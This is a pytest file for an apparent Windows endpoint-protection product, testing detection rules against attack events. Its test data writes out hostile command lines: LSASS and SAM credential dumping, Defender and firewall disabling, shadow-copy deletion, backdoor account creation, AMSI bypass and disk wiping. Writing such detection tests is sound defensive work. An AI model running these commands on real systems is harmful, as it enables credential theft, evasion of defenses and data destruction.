from __future__ import annotations

import ctypes
import json
import struct
from io import StringIO
from pathlib import Path
from types import SimpleNamespace

import pytest

from dreamav.guard.rules import RuleSet
from dreamav.gui_web.api import WebApi
from dreamav.wesp import api as esp
from dreamav.wesp import defense, worker
from dreamav.wesp.monitor import WespMonitor


@pytest.mark.parametrize(("event", "rule_id"), [
    ({"event": "process_create", "image": r"C:\Users\Public\lsass.exe"}, "wesp.process.masquerade_system_name"),
    ({"event": "process_create", "image": r"C:\Users\x\AppData\Local\Temp\a.exe"}, "wesp.process.user_writable_image"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": r"certutil -urlcache -split -f https://example.invalid/a.exe"}, "wesp.process.lolbin_download_execute"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -enc AAAAAAAA"}, "wesp.process.encoded_powershell"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -Command Invoke-WebRequest https://x.invalid/a"}, "wesp.process.powershell_download"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -w hidden -ep bypass -nop -File x.ps1"}, "wesp.process.powershell_hidden_bypass"),
    ({"event": "process_create", "image": r"C:\Windows\System32\wscript.exe",
      "command_line": r"wscript.exe \\fileserver\share\loader.js"}, "wesp.process.lolbin_download_execute"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": r"forfiles /p C:\Users\Public /m *.bat /c cmd /c @path"}, "wesp.process.lolbin_download_execute"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "fsutil usn deletejournal /d C:"}, "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "bcdedit /set {default} bootstatuspolicy ignoreallfailures"}, "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -c Set-MpPreference -DisableRealtimeMonitoring $true"},
     "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -c Add-MpPreference -ExclusionPath C:\\Temp"},
     "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -c Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False"},
     "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "diskpart /s C:\\Temp\\wipe.txt"}, "wesp.process.disk_or_volume_wipe"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -c Format-Volume -DriveLetter D -Confirm:$false"},
     "wesp.process.disk_or_volume_wipe"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "mountvol /p"}, "wesp.process.disk_or_volume_wipe"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "manage-bde -off C:"}, "wesp.process.bitlocker_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "manage-bde -protectors -delete C: -RecoveryPassword"},
     "wesp.process.bitlocker_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "net localgroup administrators backdoor /add"},
     "wesp.process.local_account_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "net user backdoor P@ssw0rd /add"}, "wesp.process.local_account_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "net accounts /minpwlen:0"}, "wesp.process.password_policy_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "wevtutil sl Security /e:false"}, "wesp.process.eventlog_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "net stop eventlog"}, "wesp.process.eventlog_tamper"),
    ({"event": "process_create", "image": r"C:\Windows\Temp\lsass.exe",
      "command_line": "lsass.exe"}, "wesp.process.masquerade_system_name"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": "vssadmin delete shadows /all"}, "wesp.process.recovery_or_defender_tamper"),
    ({"event": "process_create", "image": r"C:\Tools\procdump64.exe",
      "command_line": r"procdump64.exe -ma -accepteula 640 C:\Temp\lsass.dmp"},
     "wesp.process.credential_dump_command"),
    ({"event": "process_create", "image": r"C:\Tools\minidumper.exe",
      "command_line": r"minidumper.exe -n -t 0x2 lsass_gitmd 1468"},
     "wesp.process.credential_dump_command"),
    ({"event": "process_create", "image": r"C:\Tools\minidump64.exe",
      "command_line": r"minidump64.exe 1468 C:\Temp\out.dmp"},
     "wesp.process.credential_dump_command"),
    ({"event": "process_create", "image": r"C:\Windows.\System32\svchost.exe",
      "command_line": r"C:\Windows.\System32\svchost.exe -k netsvcs"},
     "wesp.process.magicdot_path"),
    ({"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
      "command_line": r'cmd /c "C:\Users\x\exp_dot.\loader.exe" -run'},
     "wesp.process.magicdot_path"),
    ({"event": "file_open", "path": r"C:\Users\x\exp_dot.\mimikatz.exe"},
     "wesp.file.trailing_dot_space"),
    ({"event": "process_create", "image": r"C:\Windows\System32\rundll32.exe",
      "command_line": r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 640 C:\Temp\lsass.dmp full"},
     "wesp.process.credential_dump_command"),
    ({"event": "process_create", "image": r"C:\Windows\System32\reg.exe",
      "command_line": r"reg save hklm\sam C:\Temp\sam.hiv"},
     "wesp.process.credential_dump_command"),
    ({"event": "process_create", "image": r"C:\Users\Public\MsMpEng.exe",
      "command_line": "MsMpEng.exe"}, "wesp.process.security_masquerade"),
    ({"event": "process_create", "image": r"C:\Windows\System32\schtasks.exe",
      "command_line": r'schtasks /create /tn Updater /tr "powershell -enc AAAA" /sc onlogon'},
     "wesp.process.scheduled_task_abuse"),
    ({"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
      "command_line": "powershell -c [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"},
     "wesp.process.amsi_bypass_command"),
    ({"event": "thread_create", "pid": 10, "flags": 1, "remote": True}, "wesp.thread.remote_create"),
    ({"event": "process_load_image", "pid": 10, "image": r"C:\Users\x\Downloads\evil.dll"}, "wesp.image.user_writable_load"),
    ({"event": "file_create", "path": r"C:\Users\x\Downloads\invoice.pdf.exe"}, "wesp.file.double_extension"),
    ({"event": "file_write", "path": r"C:\Users\x\Downloads\run.exe "}, "wesp.file.trailing_dot_space"),
    ({"event": "file_create", "path": r"C:\Users\x\Start Menu\Programs\Startup\a.ps1"}, "wesp.file.startup_drop"),
    ({"event": "file_create", "path": r"C:\Users\x\Desktop\tool.bat"}, "wesp.file.user_writable_drop"),
    ({"event": "file_create", "path": r"C:\Windows\System32\evil.dll",
      "image": r"C:\Users\Public\drop.exe"}, "wesp.file.system_binary_drop"),
    ({"event": "fs_set_file_security", "path": r"C:\Windows\System32\drivers\etc\hosts"}, "wesp.fs.security_descriptor_change"),
    ({"event": "fs_set_file_information", "path": r"C:\Windows\System32\cmd.exe"}, "wesp.fs.set_information_sensitive"),
    ({"event": "fs_create_file_section", "path": r"C:\Users\x\Desktop\a.exe"}, "wesp.fs.user_writable_section"),
    ({"event": "reg_set_value", "path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "value_name": "x"},
     "wesp.reg.persistence_write"),
    ({"event": "reg_set_value", "path": r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"},
     "wesp.reg.ifeo_hijack"),
    ({"event": "reg_set_value", "path": r"HKLM\System\CurrentControlSet\Services\Evil", "value_name": "ImagePath"},
     "wesp.reg.service_imagepath"),
    ({"event": "reg_set_value", "path": r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender", "value_name": "DisableAntiSpyware"},
     "wesp.reg.security_tamper"),
    ({"event": "reg_load_key", "path": r"HKLM\TempHive"}, "wesp.reg.hive_load_restore"),
    ({"event": "ob_create_handle", "target_image": r"C:\Windows\System32\lsass.exe", "desired_access": 0x1010},
     "wesp.handle.lsass_dangerous_access"),
    ({"event": "ob_create_handle", "target_image": r"C:\Windows\System32\services.exe", "desired_access": 0x20},
     "wesp.handle.critical_process_write"),
    ({"event": "ob_create_handle", "target_image": r"C:\Program Files\DreamAV\DreamAV.exe",
      "desired_access": 0x1000},
     "wesp.handle.dreamav_token_query"),
    ({"event": "ob_create_handle", "target_image": r"C:\Program Files\DreamAV\DreamAV.WebHost.exe",
      "desired_access": 0x0400},
     "wesp.handle.dreamav_token_query"),
    ({"event": "boot_load_driver", "path": r"C:\Users\x\Downloads\evil.sys", "publisher": "Evil"},
     "wesp.driver.boot_user_writable"),
    ({"event": "boot_load_driver", "path": r"C:\Temp\thirdparty.sys", "publisher": "Example", "issuer": "Example CA"},
     "wesp.driver.boot_non_microsoft"),
    ({"event": "pipe_create", "path": r"\Device\NamedPipe\psexec_svc"}, "wesp.pipe.suspicious_name"),
    ({"event": "process_terminate", "image": r"C:\Program Files\Windows Defender\MsMpEng.exe"},
     "wesp.process.terminate_security_process"),
    ({"event": "thread_start", "pid": 10, "image": r"C:\Users\x\AppData\Local\Temp\loader.exe"},
     "wesp.thread.start_user_writable_image"),
    ({"event": "file_open", "path": r"C:\Windows\System32\config\SAM"},
     "wesp.file.sensitive_credential_access"),
    ({"event": "file_read", "path": r"C:\Windows\NTDS\ntds.dit"},
     "wesp.file.sensitive_credential_access"),
    ({"event": "fs_query_file_information", "path": r"C:\Windows\System32\config\SYSTEM"},
     "wesp.fs.credential_store_query"),
    ({"event": "fs_fsctl_file", "image": r"C:\Users\x\Downloads\tool.exe",
      "path": r"C:\Windows\System32\cmd.exe"}, "wesp.fs.fsctl_from_user_writable"),
    ({"event": "fs_set_ea", "path": r"C:\Users\x\Desktop\dropper.exe"},
     "wesp.fs.extended_attribute_user_writable"),
    ({"event": "reg_open_key", "path": r"HKLM\SAM\SAM\Domains\Account"},
     "wesp.reg.credential_hive_access"),
    ({"event": "reg_query_value", "path": r"HKLM\SYSTEM\CurrentControlSet\Control\LSA\Secrets"},
     "wesp.reg.credential_hive_access"),
    ({"event": "reg_save_key", "path": r"HKLM\SAM\SAM"}, "wesp.reg.hive_save"),
    ({"event": "reg_set_value", "path": r"HKCU\Software\Classes\ms-settings\shell\open\command",
      "value_name": ""}, "wesp.reg.uac_bypass_hijack"),
    ({"event": "reg_set_value", "path": r"HKCU\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32",
      "value_name": ""}, "wesp.reg.com_hijack"),
    ({"event": "reg_set_value", "path": r"HKCU\Software\Classes\*\shellex\ContextMenuHandlers\Evil",
      "value_name": ""}, "wesp.reg.shell_extension_hijack"),
    ({"event": "reg_set_value",
      "path": r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters\Protocol_Catalog9\Catalog_Entries\000000000001",
      "value_name": ""}, "wesp.reg.winsock_tamper"),
    ({"event": "reg_set_value",
      "path": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System",
      "value_name": "DisableTaskMgr"}, "wesp.reg.policy_restriction"),
    ({"event": "volume_fsctl", "control_code": 0x00090020}, "wesp.volume.fsctl_dangerous"),
])
def test_defense_rule_catalog_matches(event, rule_id) -> None:
    ids = [row["id"] for row in defense.evaluate_event(event)]
    assert rule_id in ids


@pytest.mark.parametrize("event", [
    {"event": "process_create", "image": r"C:\Windows\System32\svchost.exe", "command_line": "svchost.exe -k netsvcs"},
    {"event": "process_create", "image": r"C:\Program Files\App\app.exe", "command_line": "app.exe --normal"},
    {"event": "file_create", "path": r"C:\Users\x\Downloads\report.pdf"},
    {"event": "reg_set_value", "path": r"HKCU\Software\Example\Prefs", "value_name": "Theme"},
    {"event": "ob_create_handle", "target_image": r"C:\Windows\System32\lsass.exe", "desired_access": 0x1000},
    {"event": "boot_load_driver", "path": r"C:\Windows\System32\drivers\demo.sys", "publisher": "Microsoft Windows", "issuer": "Microsoft Windows"},
    {"event": "pipe_create", "path": r"\Device\NamedPipe\App.NormalPipe"},
    {"event": "thread_create", "pid": 10, "flags": 0, "remote": False},
    {"event": "thread_start", "pid": 10, "image": r"C:\Program Files\App\app.exe"},
    {"event": "process_terminate", "image": r"C:\Program Files\App\worker.exe"},
    {"event": "file_open", "path": r"C:\Users\x\Documents\report.pdf"},
    {"event": "reg_open_key", "path": r"HKCU\Software\Example\Prefs"},
    {"event": "reg_save_key", "path": r"HKCU\Software\Example\Prefs"},
    {"event": "volume_fsctl", "control_code": 0x00090028},
    {"event": "fs_fsctl_file", "image": r"C:\Windows\System32\svchost.exe",
     "path": r"C:\Windows\System32\cmd.exe"},
    {"event": "fs_set_ea", "path": r"C:\Users\x\Documents\note.txt"},
    # 误报收敛：隐藏 PowerShell 但未绕过执行策略、浏览器下载 exe、普通程序配置 ACL、
    # 非敏感系统位置进程读取凭据存储、正常 WinGet/服务查询等都不应告警。
    {"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
     "command_line": "powershell -w hidden -c Get-Date"},
    {"event": "file_create", "path": r"C:\Users\x\Downloads\setup.exe", "image": r"C:\Program Files\Google\Chrome\Application\chrome.exe"},
    {"event": "fs_set_file_security", "path": r"C:\Program Files\App\config.ini"},
    {"event": "file_open", "path": r"C:\Windows\System32\config\SAM",
     "image": r"C:\Windows\System32\svchost.exe"},
    {"event": "reg_set_value", "path": r"HKCU\Software\Example\Prefs", "value_name": "Theme"},
    {"event": "reg_set_value", "path": r"HKCU\Software\Classes\CLSID\{11111111-1111-1111-1111-111111111111}\InprocServer32",
     "image": r"C:\Program Files\App\app.exe"},
    {"event": "process_create", "image": r"C:\Program Files\Windows Defender\MsMpEng.exe",
     "command_line": "MsMpEng.exe"},
    {"event": "process_create", "image": r"C:\Windows\System32\schtasks.exe",
     "command_line": "schtasks /query /tn Updater"},
    {"event": "process_create", "image": r"C:\Windows\System32\reg.exe",
     "command_line": r"reg query hklm\sam"},
    {"event": "process_create", "image": r"C:\Windows\System32\reg.exe",
     "command_line": r"reg save hklm\software C:\Temp\software.hiv"},
    {"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
     "command_line": "powershell -c Get-Process"},
    {"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
     "command_line": "manage-bde -status C:"},
    {"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
     "command_line": "net accounts"},
    {"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
     "command_line": "net localgroup administrators"},
    {"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
     "command_line": "wevtutil sl Security /e:true"},
    {"event": "process_create", "image": r"C:\Windows\System32\cmd.exe",
     "command_line": "sc query eventlog"},
    {"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
     "command_line": "powershell -c Set-MpPreference -DisableRealtimeMonitoring $false"},
    {"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
     "command_line": "powershell -c Set-MpPreference -DisableRealtimeMonitoring 0"},
    {"event": "process_create", "image": r"C:\Windows\System32\powershell.exe",
     "command_line": "powershell -c Set-NetFirewallProfile -Enabled True"},
])
def test_defense_rules_do_not_flag_benign_event(event) -> None:
    assert defense.evaluate_event(event) == []


def test_defense_catalog_summary_shape() -> None:
    summary = defense.catalog_summary()
    assert summary["rule_count"] == len(defense.RULES) == 52
    assert summary["events_total"] == 46
    assert len(summary["events_covered"]) == 38
    assert summary["unclassified_events"] == []
    assert set(summary["telemetry_only"]).isdisjoint(summary["events_covered"])
    assert len(summary["telemetry_only"]) == 8
    assert summary["by_severity"] == {"critical": 10, "high": 31, "medium": 11, "low": 0, "info": 0}
    assert len(summary["block_candidates"]) >= 14
    assert "process_create" in summary["events_covered"]
    assert len(defense.NATIVE_BLOCK_RULES) == 16
    native_ids = {rule.id for rule in defense.NATIVE_BLOCK_RULES}
    assert {"native.process.procdump_lsass", "native.process.comsvcs_minidump",
            "native.process.reg_save_hive", "native.process.certutil_download",
            "native.process.minidumper_lsass", "native.process.minidump64_lsass",
            "native.process.createdump_lsass", "native.process.sqldumper_lsass"} <= native_ids


def _wesp_string(text: str):
    encoded = text.encode("utf-16-le")
    buffer = ctypes.create_string_buffer(encoded)
    return esp.UnicodeString(len(encoded), ctypes.addressof(buffer)), buffer


def _notification(event_type: int, fields=None, parameters=0):
    queue_id = esp.GUID.from_uuid("10000000-0000-0000-0000-000000000001")
    rule_id = esp.GUID.from_uuid("20000000-0000-0000-0000-000000000002")
    data = esp.NotificationDataV1()
    data.rule_id = rule_id
    data.rule_action = esp.RULE_ACTION_NOTIFY
    data.event_type = event_type
    data.event_parameters = parameters
    header = esp.EventNotification()
    header.queue_id = queue_id
    header.version = esp.NOTIFICATION_VERSION
    header.data = ctypes.pointer(data)
    return queue_id, ctypes.addressof(header), {bytes(rule_id): (event_type, fields)}, (header, data)


def test_thread_create_event_decodes_remote_flag_and_image() -> None:
    thread = esp.ThreadInfo()
    image, image_buffer = _wesp_string(r"C:\Users\x\AppData\Local\Temp\evil.dll")
    props = (esp.Property * 2)()
    props[0].id = 1
    props[0].type = 5
    props[0].value = 77
    props[1].id = 11
    props[1].type = 8
    props[1].value = ctypes.addressof(image)
    thread.object_info.query.count = 2
    thread.object_info.query.properties = ctypes.cast(props, ctypes.POINTER(esp.Property))
    params = ctypes.create_string_buffer(44)
    ctypes.memmove(params, ctypes.byref(thread), ctypes.sizeof(thread))
    struct.pack_into("<I", params, 40, 1)
    queue_id, notification, published, refs = _notification(1, ("thread_id",), ctypes.addressof(params))

    event = esp.decode_event(notification, queue_id, published)

    assert event["event"] == "thread_create"
    assert event["thread_id"] == 77
    assert event["flags"] == 1 and event["remote"] is True
    assert event["image"] == r"C:\Users\x\AppData\Local\Temp\evil.dll"
    assert image_buffer and refs


def test_ob_create_handle_decodes_lsass_access_and_matches_rule() -> None:
    image, image_buffer = _wesp_string(r"C:\Windows\System32\lsass.exe")
    props = (esp.Property * 2)()
    props[0].id = 6
    props[0].type = 5
    props[0].value = 648
    props[1].id = 21
    props[1].type = 8
    props[1].value = ctypes.addressof(image)
    params = ctypes.create_string_buffer(80)
    struct.pack_into("<I", params, 0, 2)  # process target
    struct.pack_into("<I", params, 16, 2)  # ProcessInfo @+8, query.count @+16
    struct.pack_into("<Q", params, 24, ctypes.addressof(props))  # query.properties @+24
    struct.pack_into("<I", params, 56, 0)  # kernel handle
    struct.pack_into("<I", params, 60, 0x1010)  # desired access
    struct.pack_into("<I", params, 64, 0x1F0FFF)  # original desired access
    queue_id, notification, published, refs = _notification(8000, None, ctypes.addressof(params))

    event = esp.decode_event(notification, queue_id, published)
    matches = defense.evaluate_event(event)

    assert event["event"] == "ob_create_handle"
    assert event["target_pid"] == 648
    assert event["target_image"] == r"C:\Windows\System32\lsass.exe"
    assert event["desired_access"] == 0x1010
    assert event["original_desired_access"] == 0x1F0FFF
    assert matches and matches[0]["id"] == "wesp.handle.lsass_dangerous_access"
    assert matches[0]["verdict"] == "malicious"
    assert image_buffer and refs


def test_reg_set_value_decodes_value_name() -> None:
    key_info = ctypes.create_string_buffer(24)
    path, path_buffer = _wesp_string(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run")
    props = (esp.Property * 1)()
    props[0].id = 2
    props[0].type = 8
    props[0].value = ctypes.addressof(path)
    struct.pack_into("<I", key_info, 8, 1)
    struct.pack_into("<Q", key_info, 16, ctypes.addressof(props))
    value_name, value_buffer = _wesp_string("Updater")
    params = ctypes.create_string_buffer(64)
    struct.pack_into("<Q", params, 24, ctypes.addressof(key_info))
    ctypes.memmove(ctypes.addressof(params) + 40, ctypes.byref(value_name), ctypes.sizeof(value_name))
    queue_id, notification, published, refs = _notification(7003, None, ctypes.addressof(params))

    event = esp.decode_event(notification, queue_id, published)

    assert event["event"] == "reg_set_value"
    assert event["path"] == r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
    assert event["value_name"] == "Updater"
    assert defense.evaluate_event(event)[0]["id"] == "wesp.reg.persistence_write"
    assert path_buffer and value_buffer and refs


def test_monitor_enriches_and_routes_defense_event(tmp_path: Path) -> None:
    rows = [{"type": "event", "event": "ob_create_handle", "pid": 1,
             "target_image": r"C:\Windows\System32\lsass.exe", "desired_access": 0x1010}]
    monitor = WespMonitor(RuleSet(None, tmp_path, tmp_path))
    captured: list[dict] = []
    monitor._event_callback = captured.append
    process = SimpleNamespace(stdout=StringIO("".join(json.dumps(row) + "\n" for row in rows)),
                              stdin=StringIO(), wait=lambda timeout=2: 0, poll=lambda: 0)
    monitor._worker_stopped = True
    monitor._process = process
    monitor._read_loop(process)
    assert captured and captured[0]["rule"] == "wesp.handle.lsass_dangerous_access"
    assert captured[0]["severity"] == "critical" and captured[0]["verdict"] == "malicious"
    assert captured[0]["mitre"] == ["T1003.001", "T1055"]


def test_guard_routes_labeled_wesp_events_by_category() -> None:
    api = WebApi()
    seen: list[dict] = []

    class FakeGuard:
        running = True

        def record_external_event(self, kind, action, path="", verdict="info",
                                  score=0.0, detail="", **extra):
            seen.append({"kind": kind, "action": action, "path": path, "verdict": verdict,
                         "detail": detail, **extra})

    api._guard = FakeGuard()
    api._on_wesp_event(api._guard, {
        "event": "process_load_image", "image": r"C:\Users\x\Downloads\evil.dll",
        "rule": "wesp.image.user_writable_load", "rule_label": "WESP 用户可写目录镜像加载",
        "severity": "medium", "defense_matches": [{"id": "wesp.image.user_writable_load"}], "pid": 3,
    })
    api._on_wesp_event(api._guard, {
        "event": "file_open", "path": r"C:\Windows\System32\config\SAM",
        "rule": "wesp.file.sensitive_credential_access", "rule_label": "WESP 敏感凭据存储访问",
        "severity": "high", "defense_matches": [{"id": "wesp.file.sensitive_credential_access"}], "pid": 4,
    })
    assert seen[0]["kind"] == "process" and seen[0]["action"] == "wesp_load_image_rule"
    assert seen[0]["verdict"] == "suspicious" and "主动防御规则命中" in seen[0]["detail"]
    assert seen[1]["kind"] == "file" and seen[1]["action"] == "wesp_file_rule"
    assert seen[1]["verdict"] == "suspicious"
    api._on_wesp_event(api._guard, {
        "event": "ob_create_handle", "rule": "wesp.handle.lsass_dangerous_access",
        "rule_label": "WESP LSASS 危险句柄访问", "severity": "critical",
        "target_image": r"C:\Windows\System32\lsass.exe", "pid": 42,
    })
    api._on_wesp_event(api._guard, {
        "event": "reg_set_value", "path": r"HKLM\System\CurrentControlSet\Services\Evil",
        "rule": "wesp.reg.service_imagepath", "rule_label": "WESP 服务配置写入",
        "severity": "medium", "value_name": "ImagePath",
    })
    api._on_wesp_event(api._guard, {
        "event": "fs_set_file_security", "path": r"C:\Windows\System32\cmd.exe",
        "rule": "wesp.fs.security_descriptor_change", "rule_label": "WESP 敏感文件 ACL 修改",
        "severity": "high",
    })
    assert seen[2]["kind"] == "process" and seen[2]["action"] == "wesp_handle"
    assert seen[2]["verdict"] == "malicious"
    assert seen[3]["kind"] == "registry" and seen[3]["action"] == "wesp_registry_rule"
    assert seen[4]["kind"] == "file" and seen[4]["action"] == "wesp_file_rule"
    assert seen[4]["verdict"] == "suspicious"


def test_r0_driver_events_evaluate_through_shared_rules_and_guard_emit() -> None:
    from dreamav.guard.core import Guard
    from dreamav.r0.defense import evaluate_client_batch

    class FakeR0Client:
        def drain_events(self, limit=128):
            return [
                {"type": "process", "action": "observed", "process_id": 10,
                 "process_path": r"C:\Users\Public\lsass.exe", "parent_process_id": 1},
                {"type": "registry", "action": "blocked", "process_id": 5,
                 "process_path": r"C:\Users\Public\dropper.exe",
                 "key_path": r"\Registry\Machine\Software\Microsoft\Windows\CurrentVersion\Run",
                 "value_name": "Updater"},
                {"type": "process", "action": "blocked", "process_id": 11,
                 "process_path": r"C:\Program Files\App\ok.exe", "parent_process_id": 1},
            ]

        def drain_image_events(self, limit=64):
            return [{"image_path": r"C:\Users\x\AppData\Local\Temp\evil.dll"}]

        def drain_thread_events(self, limit=32):
            return [{"event": "created", "process_id": 1, "thread_id": 2},
                    {"event": "exited", "process_id": 1, "thread_id": 2}]

    rows = evaluate_client_batch(FakeR0Client())
    normalized = [row["normalized"]["event"] for row in rows]
    assert normalized == ["process_create", "reg_set_value", "process_create", "process_load_image"]
    assert rows[0]["matches"][0]["id"] in ("wesp.process.masquerade_system_name",
                                           "wesp.process.user_writable_image")
    assert rows[1]["blocked"] is True and rows[1]["matches"][0]["id"] in (
        "wesp.reg.persistence_write", "wesp.file.user_writable_drop")
    assert any(m["id"] == "wesp.reg.persistence_write" for m in rows[1]["matches"])
    assert rows[2]["blocked"] is True and rows[2]["matches"] == []
    assert rows[3]["matches"][0]["id"] == "wesp.image.user_writable_load"

    emitted: list[dict] = []

    class Sink:
        def _emit(self, kind, action, path="", verdict="info", score=0.0, detail="", **extra):
            emitted.append({"kind": kind, "action": action, "path": path,
                            "verdict": verdict, "detail": detail, **extra})

    Guard._record_r0_telemetry(Sink(), rows[0])
    Guard._record_r0_telemetry(Sink(), rows[1])
    Guard._record_r0_telemetry(Sink(), rows[2])
    assert emitted[0]["action"] == "r0_process_rule" and emitted[0]["backend"] == "r0"
    assert emitted[0]["rule"] in ("wesp.process.masquerade_system_name",
                                  "wesp.process.user_writable_image")
    assert emitted[1]["kind"] == "registry" and emitted[1]["action"] == "r0_registry_rule"
    assert emitted[2]["action"] == "r0_blocked" and emitted[2]["verdict"] == "suspicious"


def test_new_wesp_rules_feed_scenario_correlation() -> None:
    from dreamav.guard.correlator import BehaviorCorrelator

    hits: list[dict] = []
    correlator = BehaviorCorrelator(lambda hit: hits.append(hit.to_dict()))
    assert correlator.observe_signal(
        "wesp", "wesp.reg.uac_bypass_hijack", pid=101, name="dropper.exe",
        path=r"C:\Users\Public\dropper.exe", detail="UAC bypass registry hijack") is False
    assert correlator.observe_signal(
        "wesp", "wesp.reg.policy_restriction", pid=102, name="dropper.exe",
        path=r"C:\Users\Public\dropper.exe", detail="DisableTaskMgr policy") is True
    assert any(hit["rule_id"] == "scenario.defense_evasion_chain" for hit in hits)

    hits.clear()
    correlator2 = BehaviorCorrelator(lambda hit: hits.append(hit.to_dict()))
    correlator2.observe_signal(
        "wesp", "wesp.reg.com_hijack", pid=201, name="loader.exe",
        path=r"C:\Users\Public\loader.exe", detail="HKCU COM hijack")
    correlator2.observe_signal(
        "command", "cmd.powershell_download", pid=202, detail="download payload")
    assert any(hit["rule_id"] == "scenario.persistence_payload_chain" for hit in hits)


def test_worker_drops_unmatched_high_volume_events(monkeypatch: pytest.MonkeyPatch) -> None:
    consumer = worker.ProcessCreateMonitor("10000000-0000-0000-0000-000000000001", "test",
                                           "385000.12345", all_events=False)
    emitted: list[dict] = []
    monkeypatch.setattr(worker, "_emit", emitted.append)
    consumer._consume({"event": "thread_start", "event_type": 2, "thread_id": 9, "pid": 1})
    consumer._consume({"event": "pipe_create", "event_type": 5000,
                       "path": r"\Device\NamedPipe\App.Normal", "pid": 1})
    consumer._consume({"event": "ob_create_handle", "event_type": 8000,
                       "target_image": r"C:\Windows\System32\lsass.exe",
                       "desired_access": 0x1010, "pid": 1})
    assert [row["event"] for row in emitted] == ["ob_create_handle"]
    assert emitted[0]["type"] == "event"
    assert worker.evaluate_event({"event": "thread_create", "flags": 1})[0]["id"] == "wesp.thread.remote_create"


def test_r0_thread_events_v2_remote_flag_matches_shared_rule() -> None:
    from dreamav.r0.defense import evaluate_client_batch

    class FakeR0Client:
        def drain_events(self, limit=128):
            return []

        def drain_image_events(self, limit=64):
            return []

        def drain_thread_events(self, limit=32):
            return [
                {"event": "created", "process_id": 400, "thread_id": 401,
                 "creator_process_id": 4, "creator_thread_id": 12,
                 "flags": 3, "remote_create": True, "system_creator": True,
                 "event_version": 2},
                {"event": "created", "process_id": 500, "thread_id": 501,
                 "creator_process_id": 0, "flags": 0, "remote_create": False,
                 "event_version": 1},
            ]

    rows = evaluate_client_batch(FakeR0Client())
    assert len(rows) == 1
    assert rows[0]["normalized"]["event"] == "thread_create"
    assert rows[0]["normalized"]["remote"] is True
    assert rows[0]["normalized"]["creator_pid"] == 4
    assert rows[0]["normalized"]["system_creator"] is True
    assert rows[0]["matches"][0]["id"] == "wesp.thread.remote_create"


def test_r0_handle_audit_events_reach_guard_and_preserve_guard_modes() -> None:
    from dreamav.guard.core import Guard
    from dreamav.r0.defense import evaluate_client_batch

    class FakeR0Client:
        def drain_events(self, limit=128):
            return []

        def drain_image_events(self, limit=64):
            return []

        def drain_thread_events(self, limit=32):
            return []

        def drain_handle_events(self, limit=64):
            return [
                {"caller_process_id": 100, "target_process_id": 200,
                 "target_type": "thread", "operation": "create",
                 "original_access": 0x1002, "result_access": 0x1000,
                 "flags": 0x08, "thread_handle_guard": True},
                {"caller_process_id": 101, "target_process_id": 201,
                 "target_type": "process", "operation": "create",
                 "original_access": 0x28, "result_access": 0x28,
                 "flags": 0x10, "memory_guard": True},
                {"caller_process_id": 102, "target_process_id": 202,
                 "target_type": "process", "operation": "duplicate",
                 "original_access": 0x28, "result_access": 0,
                 "flags": 0x30, "memory_guard": True,
                  "memory_guard_blocked": True},
                {"caller_process_id": 103, "target_process_id": 203,
                 "target_type": "process", "operation": "create",
                 "original_access": 0xFFFF, "result_access": 0xFFFF,
                 "flags": 0x01, "self_protected": True},
                {"caller_process_id": 104, "target_process_id": 204,
                 "target_type": "process", "operation": "create",
                 "original_access": -1, "result_access": 0,
                 "flags": 0x04, "remote_thread_guard": True},
                {"caller_process_id": 105, "target_process_id": 205,
                 "target_type": "process", "operation": "create",
                 "original_access": "bad", "result_access": 0,
                 "flags": 0x04, "remote_thread_guard": True},
